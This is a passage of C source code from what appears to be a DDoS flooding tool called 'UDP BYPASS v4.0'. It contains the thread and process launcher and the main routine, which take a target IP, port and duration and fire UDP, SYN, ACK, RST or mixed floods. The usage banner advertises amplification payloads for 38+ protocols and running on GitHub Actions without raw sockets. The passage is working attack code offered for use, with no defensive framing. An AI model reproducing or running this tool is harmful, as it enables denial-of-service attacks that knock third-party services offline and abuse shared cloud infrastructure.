    config_t *cfg = thread->cfg;

    bind_core(thread->thread_id);
    seed_rng(thread->thread_id + thread->process_id * 10000);
    build_shuffle_table();

    switch (cfg->method) {
        case METHOD_UDP:
            if (cfg->use_gso) flood_gso(cfg, thread->thread_id);
            else flood_sendmmsg(cfg, thread->thread_id);
            break;
        case METHOD_SYN:
            flood_syn(cfg, thread->thread_id);
            break;
        case METHOD_ACK:
            flood_ack(cfg, thread->thread_id);
            break;
        case METHOD_RST:
            flood_rst(cfg, thread->thread_id);
            break;
        case METHOD_MIXED:
            flood_mixed(cfg, thread->thread_id);
            break;
        default:
            if (cfg->use_gso) flood_gso(cfg, thread->thread_id);
            else flood_sendmmsg(cfg, thread->thread_id);
            break;
    }

    return NULL;
}

/* ==================== RUN FLOOD ==================== */
void run_flood(config_t *cfg, int process_id) {
    pthread_t tid[MAX_THREADS];
    thread_arg_t args[MAX_THREADS];

    for (int i = 0; i < cfg->threads; i++) {
        args[i].cfg = cfg;
        args[i].thread_id = i;
        args[i].process_id = process_id;
        pthread_create(&tid[i], NULL, flood_thread, &args[i]);
    }

    for (int i = 0; i < cfg->threads; i++) {
        pthread_join(tid[i], NULL);
    }
}

/* ==================== GSO AVAILABILITY CHECK ==================== */
static int check_gso_support(void) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;

    uint16_t val = 1472;
    int ret = setsockopt(sock, SOL_UDP, UDP_SEGMENT, &val, sizeof(val));
    close(sock);
    return (ret == 0);
}

/* ==================== METHOD NAME ==================== */
static const char* method_name(int method) {
    switch (method) {
        case METHOD_UDP:   return "UDP";
        case METHOD_SYN:   return "SYN";
        case METHOD_ACK:   return "ACK";
        case METHOD_RST:   return "RST";
        case METHOD_MIXED: return "MIXED (UDP+SYN+ACK+RST)";
        default:           return "UDP";
    }
}

/* ==================== MAIN ==================== */
int main(int argc, char *argv[]) {
    signal(SIGPIPE, SIG_IGN);  /* Ignore broken pipe for TCP methods */

    if (argc < 4) {
        printf("╔══════════════════════════════════════════════════╗\n");
        printf("║       UDP BYPASS v4.0 — ULTIMATE POWER          ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ Usage:                                           ║\n");
        printf("║   %s <ip> <port> <time> [method]      ║\n", argv[0]);
        printf("║   [pkt_size] [burst] [threads] [processes]       ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ Methods:                                         ║\n");
        printf("║   0 = UDP  (GSO/sendmmsg, 38+ protocols)         ║\n");
        printf("║   1 = SYN  (TCP connect flood)                   ║\n");
        printf("║   2 = ACK  (TCP data flood, ACK+PSH storm)       ║\n");
        printf("║   3 = RST  (TCP RST via SO_LINGER)               ║\n");
        printf("║   4 = MIXED (all methods combined)               ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ v4.0 Features:                                   ║\n");
        printf("║  • 5 attack methods (UDP/SYN/ACK/RST/MIXED)      ║\n");
        printf("║  • No raw socket needed (GitHub Actions OK)      ║\n");
        printf("║  • GSO double-buffer (1 call = ~44 pkts)         ║\n");
        printf("║  • 16 sockets/thread, 128MB send buffers         ║\n");
        printf("║  • 38+ protocol payloads with amplification      ║\n");
        printf("║  • Cache-aligned memory + L1 prefetch            ║\n");
        printf("║  • Multi-process × multi-thread × multi-sock     ║\n");
        printf("╚══════════════════════════════════════════════════╝\n");
        return 1;
    }

    config_t cfg;
    memset(&cfg, 0, sizeof(cfg));
    strncpy(cfg.ip_target, argv[1], sizeof(cfg.ip_target) - 1);
    cfg.port = atoi(argv[2]);
    cfg.duration = atoi(argv[3]);
    cfg.method = (argc >= 5) ? atoi(argv[4]) : METHOD_UDP;
    cfg.packet_size = (argc >= 6) ? atoi(argv[5]) : MAX_PACKET_SIZE;
    cfg.burst_size = (argc >= 7) ? atoi(argv[6]) : MAX_BURST;

    int nproc = sysconf(_SC_NPROCESSORS_ONLN);

    cfg.threads = (argc >= 8) ? atoi(argv[7]) : nproc;
    if (cfg.threads > MAX_THREADS) cfg.threads = MAX_THREADS;
    if (cfg.threads < 1) cfg.threads = 1;

    cfg.num_processes = (argc >= 9) ? atoi(argv[8]) : nproc;
    if (cfg.num_processes > 256) cfg.num_processes = 256;
    if (cfg.num_processes < 1) cfg.num_processes = 1;

    /* Validate method */
    if (cfg.method < 0 || cfg.method > 4) cfg.method = METHOD_UDP;

    /* Auto-detect GSO support (only for UDP methods) */
    cfg.use_gso = (cfg.method == METHOD_UDP || cfg.method == METHOD_MIXED) ? check_gso_support() : 0;

    int total_sockets = cfg.num_processes * cfg.threads * SOCKETS_PER_THREAD;
    int pkts_per_syscall = cfg.use_gso ? (GSO_BATCH_SIZE / cfg.packet_size) : cfg.burst_size;

    printf("╔══════════════════════════════════════════════════╗\n");
    printf("║         UDP BYPASS v4.0 — ULTIMATE POWER        ║\n");
    printf("╠══════════════════════════════════════════════════╣\n");
    printf("║ Target     : %-34s║\n", cfg.ip_target);
    printf("║ Port       : %-34d║\n", cfg.port);
    printf("║ Duration   : %-32ds ║\n", cfg.duration);
    printf("║ Method     : %-34s║\n", method_name(cfg.method));
    printf("║ Pkt Size   : %-32dB ║\n", cfg.packet_size);
    printf("║ Processes  : %-34d║\n", cfg.num_processes);
    printf("║ Threads    : %-34d║\n", cfg.threads);
    printf("║ Sockets    : %-34d║\n", total_sockets);
    if (cfg.method == METHOD_UDP || cfg.method == METHOD_MIXED) {
        printf("║ GSO Mode   : %-34s║\n", cfg.use_gso ? "ON (~44 pkts/syscall)" : "OFF (sendmmsg fallback)");
        printf("║ Pkts/call  : ~%-33d║\n", pkts_per_syscall);
        printf("║ Burst      : %-34d║\n", cfg.burst_size);
    }
    if (cfg.method == METHOD_SYN || cfg.method == METHOD_RST || cfg.method == METHOD_MIXED) {
        printf("║ TCP Batch  : %-34d║\n", TCP_CONNECT_BATCH);
    }
    if (cfg.method == METHOD_ACK || cfg.method == METHOD_MIXED) {
        printf("║ TCP Pool   : %-34d║\n", TCP_MAX_CONCURRENT);
        printf("║ Junk Size  : %-32dB ║\n", TCP_JUNK_SIZE);
    }
    printf("║ Sndbuf     : %-32dMB ║\n", SNDBUF_SIZE / 1024 / 1024);
    printf("╚══════════════════════════════════════════════════╝\n");

    if (cfg.method == METHOD_UDP || cfg.method == METHOD_MIXED) {
        printf("[*] Generating payloads...\n");
        generate_payloads();
        printf("[*] Loaded %d payloads (38+ protocols + random junk)\n", total_payloads);
    }

    printf("[+] LAUNCHING %s FLOOD — %d workers\n",
           method_name(cfg.method), cfg.num_processes * cfg.threads);

    for (int i = 0; i < cfg.num_processes; i++) {
        pid_t pid = fork();
        if (pid == 0) {
            run_flood(&cfg, i);
            exit(0);
        }
    }

    for (int i = 0; i < cfg.num_processes; i++) wait(NULL);

    printf("[+] Flood complete.\n");
    return 0;
}
